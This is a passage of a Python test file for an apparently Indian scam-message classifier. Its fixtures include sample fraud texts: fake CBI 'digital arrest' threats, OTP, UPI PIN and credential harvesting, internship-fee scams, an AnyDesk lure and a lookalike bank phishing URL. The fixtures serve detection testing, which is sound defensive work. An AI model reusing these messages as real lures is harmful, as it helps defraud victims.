            "never conduct 'Digital Arrest' or interrogate citizens over Skype or WhatsApp video calls. "
            "Never transfer money to any escrow account under fake arrest warrant threats."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")

    def test_v4_genuine_news_reporting_about_digital_arrest_safe(self) -> None:
        msg = (
            "News Report: Cyber crime police busted a fake Digital Arrest racket today after "
            "fraudsters impersonating CBI and ED officers threatened victims with fake money laundering warrants."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertNotIn(body["verdict"], ("SCAM_TRAP", "SUSPICIOUS"))
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "NOT_DETECTED")

    def test_v5_existing_otp_upi_scam_without_authority_preserves_category(self) -> None:
        msg = (
            "Congratulations! Scan this QR code and enter your UPI PIN right now to claim "
            "your Rs. 5,000 cashback reward."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertNotEqual(body["detected_trap_type"], "digital_arrest_impersonation")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "DETECTED")

    def test_w1_verified_legitimate_college_exam_fee_notice_safe(self) -> None:
        msg = (
            "JNTUH Examination Branch Notification: B.Tech III-II Regular & Supplementary "
            "Examination Fee (Rs. 1,500) payment window is open on the official university "
            "student portal https://jntuh.ac.in/exam-portal. Log in with your hall ticket "
            "roll number; never share your OTP or banking password with anyone."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertEqual(body["url_classification"], "BENIGN")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertTrue(
            any("verified institutional payment context" in d.lower() for d in body["detected_evidence"]),
            msg=body["detected_evidence"],
        )

    def test_w2_fake_internship_registration_fee_high_risk(self) -> None:
        msg = (
            "Congratulations! You are selected for Software Engineering Internship with "
            "Rs. 30,000 monthly stipend. Pay Rs. 1,499 internship registration fee via UPI "
            "to confirm your offer letter."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")

    def test_w3_suspicious_job_application_payment_high_risk(self) -> None:
        msg = (
            "Shortlisted for Associate Analyst role. Please pay Rs. 750 job application fee "
            "to hr-recruitment@okaxis to process your interview schedule."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")

    def test_w4_ambiguous_college_payment_request_needs_context(self) -> None:
        msg = (
            "College Notice: Students must pay Rs. 2,500 semester examination fee before Friday "
            "using the link at https://deccan-campus-payments.example/exam-fees."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "NEEDS_CONTEXT")
        self.assertEqual(body["ui_verdict"], "NEEDS_CONTEXT")
        self.assertEqual(body["review_status"], "NEEDS_VERIFICATION")
        self.assertNotIn(body["verdict"], ("SAFE", "SCAM_TRAP"))
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "UNKNOWN")
        self.assertEqual(body["detected_trap_type"], "unverified_payment_context")

    def test_w5_authority_impersonation_payment_preserves_digital_arrest(self) -> None:
        msg = (
            "Income Tax & CBI Special Investigation notice: Your PAN is flagged for illegal "
            "hawala funds. Pay Rs. 40,000 clearance amount to RBI safe custody escrow account "
            "to avoid non-bailable arrest."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertEqual(body["detected_trap_type"], "digital_arrest_impersonation")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")

    def test_x1_telugu_english_otp_harvesting_high_risk(self) -> None:
        msg = (
            "Ventane mee SBI account block avtundi! Mee OTP, CVV mariyu bank details "
            "message lo reply cheyandi leda card freeze avutundi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")

    def test_x2_telugu_english_fake_internship_payment_high_risk(self) -> None:
        msg = (
            "Congratulations! Mee internship select ayindi with Rs. 25,000 stipend. "
            "Slot confirm cheyadaniki Rs. 999 internship registration fee ventane GPay lo pampandi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")

    def test_x3_telugu_english_digital_arrest_impersonation_category(self) -> None:
        msg = (
            "Mumbai Cyber Crime CBI police notice: Mee Aadhaar peru meeda narcotics parcel "
            "book ayindi, non-bailable warrant vachindi. Video call lo undandi, family ki "
            "cheppakandi, case clearance ki Rs. 50,000 escrow account ki pampandi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "digital_arrest_impersonation")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")

    def test_x4_telugu_english_protective_otp_warning_safe(self) -> None:
        msg = (
            "Cyber safety alert: Police, CBI leda bank adhikarulu video call lo digital arrest "
            "cheyaru mariyu eppudu mee OTP, PIN, CVV, bank details adagaru. Evariki kuda ivvaddu."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "NOT_DETECTED")

    def test_x5_benign_telugu_english_college_announcement_safe(self) -> None:
        msg = (
            "Students notice: Repu CSE department lo AI seminar jarugutundi, "
            "registration fee emi ledu. Mee college ID card tho attend avvandi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertNotIn(body["verdict"], ("SCAM_TRAP", "SUSPICIOUS"))
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")

    def test_y1_otp_harvesting_reason_code_and_supporting_evidence(self) -> None:
        msg = "Urgent: Your HDFC account will be blocked. Reply with your OTP and banking password immediately."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        codes = body.get("reason_codes", [])
        self.assertIn("OTP_HARVESTING_REQUEST", codes)
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", codes)
        self.assertNotIn("UNKNOWN", codes)
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertTrue(any("otp" in d.lower() for d in body["detected_evidence"]))

    def test_y2_digital_arrest_impersonation_authority_reason_code(self) -> None:
        msg = (
            "CBI Special Investigation notice: Your Aadhaar is linked to a narcotics parcel "
            "and money laundering warrant. Stay on Skype video call under Digital Arrest and "
            "transfer Rs. 50,000 to RBI escrow account."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertEqual(body["detected_trap_type"], "digital_arrest_impersonation")
        codes = body.get("reason_codes", [])
        self.assertIn("AUTHORITY_IMPERSONATION", codes)
        self.assertIn("DIGITAL_ARREST_COERCION", codes)
        self.assertNotIn("UNKNOWN", codes)
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")

    def test_y3_fake_internship_payment_recruitment_reason_code(self) -> None:
        msg = (
            "Congratulations! You are shortlisted for Data Analyst Internship with Rs. 35,000 stipend. "
            "Pay Rs. 1,499 internship registration fee via UPI to confirm your seat."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        codes = body.get("reason_codes", [])
        self.assertIn("RECRUITMENT_PAYMENT_DEMAND", codes)
        self.assertNotIn("UNKNOWN", codes)
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")

    def test_y4_telugu_english_credential_harvesting_reason_code_and_evidence(self) -> None:
        msg = (
            "Ventane mee SBI bank account block avtundi! Mee OTP mariyu banking password "
            "message lo reply cheyandi leda card freeze avutundi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        codes = body.get("reason_codes", [])
        self.assertIn("OTP_HARVESTING_REQUEST", codes)
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", codes)
        self.assertNotIn("UNKNOWN", codes)
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertIn("otp", body["evidence"]["otp_request"]["evidence"].lower())

    def test_y5_protective_otp_warning_safe_without_malicious_reason_codes(self) -> None:
        msg = (
            "Security Advisory: Banks and police will never ask for your OTP, UPI PIN, "
            "or banking password. Never share your OTP or password with anyone."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        codes = body.get("reason_codes", [])
        self.assertIn("PROTECTIVE_SAFETY_WARNING", codes)
        malicious_codes = {
            "OTP_HARVESTING_REQUEST",
            "UPI_PIN_HARVESTING_REQUEST",
            "CREDENTIAL_HARVESTING_REQUEST",
            "DIGITAL_ARREST_COERCION",
            "AUTHORITY_IMPERSONATION",
            "BANK_BRAND_IMPERSONATION",
            "RECRUITMENT_PAYMENT_DEMAND",
            "SUSPICIOUS_COURSE_PAYMENT_DEMAND",
            "UPFRONT_PAYMENT_DEMAND",
            "ACCOUNT_SUSPENSION_THREAT",
            "BRAND_IMPERSONATION",
            "UNKNOWN",
        }
        self.assertFalse(any(c in malicious_codes for c in codes), msg=codes)

    def test_z1_group_funnel_without_payment_excludes_informal_payment_channel(self) -> None:
        msg = (
            "Congratulations! You are selected for Google Remote Internship without interview. "
            "Join our WhatsApp group immediately, add 5 friends, and confirm your offer letter."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        codes = body.get("reason_codes", [])
        self.assertIn("GROUP_FUNNEL_RECRUITMENT", codes)
        self.assertNotIn("INFORMAL_PAYMENT_CHANNEL", codes)

    def test_z2_personal_upi_handle_still_emits_informal_payment_channel(self) -> None:
        msg = (
            "Your application is shortlisted for Associate Analyst position. Please pay Rs. 750 "
            "job application fee to hr-desk@okaxis to process your interview call."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        codes = body.get("reason_codes", [])
        self.assertIn("RECRUITMENT_PAYMENT_DEMAND", codes)
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", codes)

    def test_z3_suspicious_direct_payment_demand_still_detected(self) -> None:
        msg = (
            "You are selected for Tech Support Analyst role. Pay Rs. 999 onboarding fee via WhatsApp "
            "personal number and share payment screenshot to confirm joining."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        codes = body.get("reason_codes", [])
        self.assertIn("RECRUITMENT_PAYMENT_DEMAND", codes)
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", codes)

    def test_z4_fake_internship_scam_remains_scam_trap(self) -> None:
        msg = (
            "Immediate internship selection call! Join our Telegram group, invite 3 friends "
            "without interview, and confirm your remote internship offer today."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        codes = body.get("reason_codes", [])
        self.assertIn("GROUP_FUNNEL_RECRUITMENT", codes)
        self.assertNotIn("INFORMAL_PAYMENT_CHANNEL", codes)

    def test_z5_legitimate_no_payment_announcement_remains_safe(self) -> None:
        msg = (
            "Attention B.Tech students: The semester lab timetable is posted on the official "
            "notice board and https://www.iitb.ac.in/en/education/academic-calendar. "
            "Bring your student ID card tomorrow at 9:30 AM."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        codes = body.get("reason_codes", [])
        self.assertNotIn("INFORMAL_PAYMENT_CHANNEL", codes)
        self.assertNotIn("GROUP_FUNNEL_RECRUITMENT", codes)

    def test_aa1_gerund_upi_pin_harvesting_with_qr_context(self) -> None:
        msg = "Scan this QR and claim your cashback by entering your 4-digit UPI PIN."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "DETECTED")
        self.assertIn(
            "by entering your 4-digit upi pin",
            body["evidence"]["upi_pin_request"]["evidence"].lower(),
        )
        codes = body.get("reason_codes", [])
        self.assertIn("UPI_PIN_HARVESTING_REQUEST", codes)
        self.assertIn("QR_COLLECT_PAYMENT_PROMPT", codes)
        self.assertNotIn("UNKNOWN", codes)
        self.assertTrue(
            any("upi pin" in d.lower() for d in body["detected_evidence"]),
            msg=body["detected_evidence"],
        )

    def test_aa2_otp_harvesting_with_intervening_support_code(self) -> None:
        msg = "Install AnyDesk and share the 9-digit support code along with your OTP."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertIn(
            "share the 9-digit support code along with your otp",
            body["evidence"]["otp_request"]["evidence"].lower(),
        )
        codes = body.get("reason_codes", [])
        self.assertIn("OTP_HARVESTING_REQUEST", codes)
        self.assertIn("REMOTE_ACCESS_APP_COERCION", codes)
        self.assertNotIn("UNKNOWN", codes)
        self.assertTrue(
            any("otp" in d.lower() for d in body["detected_evidence"]),
            msg=body["detected_evidence"],
        )

    def test_aa3_protective_warning_mentioning_upi_pin_safe(self) -> None:
        msg = (
            "Safety Reminder: Never claim any prize or cashback by entering your 4-digit UPI PIN, "
            "and never share your PIN with callers."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        codes = body.get("reason_codes", [])
        self.assertIn("PROTECTIVE_SAFETY_WARNING", codes)
        self.assertNotIn("UPI_PIN_HARVESTING_REQUEST", codes)

    def test_aa4_educational_explanation_mentioning_otp_safe(self) -> None:
        msg = (
            "An OTP is a temporary two-factor authentication security code for your personal use "
            "and is never required to receive money."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        codes = body.get("reason_codes", [])
        self.assertNotIn("OTP_HARVESTING_REQUEST", codes)
        self.assertNotIn("CREDENTIAL_HARVESTING_REQUEST", codes)

    def test_aa5_ambiguous_otp_mention_retains_unknown_verdict(self) -> None:
        msg = "Your OTP is important."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "UNKNOWN")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "UNKNOWN")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "UNKNOWN")
        codes = body.get("reason_codes", [])
        self.assertIn("AMBIGUOUS_CREDENTIAL_MENTION_MISSING_INTENT", codes)
        self.assertNotIn("OTP_HARVESTING_REQUEST", codes)

    def test_ab1_official_iitb_https_url_emits_verified_official_code(self) -> None:
        msg = (
            "Attention B.Tech students: The semester lab timetable is posted on the official "
            "notice board and https://www.iitb.ac.in/en/education/academic-calendar. "
            "Bring your student ID card tomorrow at 9:30 AM."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["url_classification"], "BENIGN")
        self.assertIn("VERIFIED_OFFICIAL_DOMAIN", body.get("lexical_flags", []))
        self.assertTrue(body["extracted_urls"][0].get("is_official"))
        codes = body.get("reason_codes", [])
        self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", codes)
        self.assertNotIn("NO_THREAT_INDICATORS_DETECTED", codes)

    def test_ab2_official_uidai_https_url_emits_verified_official_code(self) -> None:
        msg = "Update your Aadhaar demographic details only through https://uidai.gov.in/."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["url_classification"], "BENIGN")
        self.assertIn("VERIFIED_OFFICIAL_DOMAIN", body.get("lexical_flags", []))
        self.assertTrue(body["extracted_urls"][0].get("is_official"))
        codes = body.get("reason_codes", [])
        self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", codes)
        self.assertNotIn("NO_THREAT_INDICATORS_DETECTED", codes)

    def test_ab3_arbitrary_https_domain_no_verified_official_code(self) -> None:
        msg = "Check details at https://arbitrary-unverified-portal.example/info"
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertNotEqual(body["verdict"], "SAFE")
        self.assertFalse(body["extracted_urls"][0].get("is_official"))
        self.assertNotIn("VERIFIED_OFFICIAL_DOMAIN", body.get("lexical_flags", []))
        codes = body.get("reason_codes", [])
        self.assertNotIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", codes)

    def test_ab4_lookalike_bank_phishing_url_no_verified_official_code(self) -> None:
        msg = (
            "Dear SBI customer, your YONO banking account will be blocked tonight. "
            "Verify OTP at https://onlinesbi-kyc-update.xyz/login immediately."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertFalse(body["extracted_urls"][0].get("is_official"))
        codes = body.get("reason_codes", [])
        self.assertNotIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", codes)
        self.assertIn("BRAND_IMPERSONATION", codes)

    def test_ab5_verified_institutional_payment_preserves_safe_and_code(self) -> None:
        msg = (
            "JNTUH Examination Branch Notification: B.Tech III-II Regular Examination Fee "
            "(Rs. 1,500) payment is open on the official university portal "
            "https://jntuh.ac.in/exam-portal. Never share your OTP or password."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        codes = body.get("reason_codes", [])
        self.assertIn("VERIFIED_INSTITUTIONAL_PAYMENT", codes)
        self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", codes)
        self.assertIn("PROTECTIVE_SAFETY_WARNING", codes)

    def test_ac1_needs_context_identical_summary_and_note_shown_once(self) -> None:
        msg = (
            "College Notice: Students must pay Rs. 2,500 semester examination fee before Friday "
            "using the link at https://deccan-campus-payments.example/exam-fees."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "NEEDS_CONTEXT")
        note = body.get("score_alignment_note", "")
        self.assertIn("Missing official domain verification", note)
        self.assertEqual(body["summary"], note)
        self.assertEqual(body["reality_check"], note)
        self.assertEqual(
            body["reality_check"].count("Missing official domain verification"),
            1,
            msg=body["reality_check"],
        )

    def test_ac2_needs_context_distinct_explanations_preserve_both(self) -> None:
        msg = (
            "College Notice: Students must pay Rs. 2,500 semester examination fee before Friday "
            "using the link at https://deccan-campus-payments.example/exam-fees."
        )
        with mock.patch.object(
            url_matter_classifier,
            "find_user_feedback_match",
            return_value={"matched": True, "label": 0, "trap_type": "safe_official_resource", "similarity": 1.0},
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "NEEDS_CONTEXT")
        self.assertIn("Security rule overrode ML prediction", body["reality_check"])
        self.assertIn("Missing official domain verification", body["reality_check"])
        self.assertEqual(
            body["reality_check"].count("Missing official domain verification"),
            1,
            msg=body["reality_check"],
        )

    def test_ac3_verify_first_duplicate_explanation_appears_once(self) -> None:
        msg = "Please complete the formality immediately as discussed."
        fake_probs = mock.MagicMock()
        fake_probs.predict_proba.return_value = [[0.05, 0.95]]
        with mock.patch.object(url_matter_classifier, "pipeline", fake_probs), mock.patch.object(
            url_matter_classifier, "find_user_feedback_match", return_value=None
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        note = body.get("score_alignment_note", "")
        self.assertTrue(note)
        self.assertEqual(body["summary"], note)
        self.assertEqual(body["reality_check"], note)
        self.assertEqual(
            body["reality_check"].count("ML flagged urgency wording"),
            1,
            msg=body["reality_check"],
        )

    def test_ac4_existing_high_risk_explanation_unchanged(self) -> None:
        msg = "Urgent: Reply to this message with your OTP and banking password immediately."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["risk_level"], "HIGH_RISK")
        self.assertTrue(body["reality_check"].startswith("Detected risk evidence:"))
        self.assertEqual(body["summary"], body["reality_check"])

    def test_ac5_existing_safe_explanation_unchanged(self) -> None:
        msg = (
            "Security Advisory: Our bank will never ask for your OTP or banking password. "
            "Never share your OTP with anyone."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertTrue(body["reality_check"].startswith("Benign Communication: No specific risk indicators detected."))
        self.assertEqual(body["summary"], body["reality_check"])

    def test_ad1_identical_explanations_deduplicated(self) -> None:
        text = "Missing official domain verification: verify this portal directly before paying Rs. 2,500."
        combined = _combine_distinct_explanations(text, text)
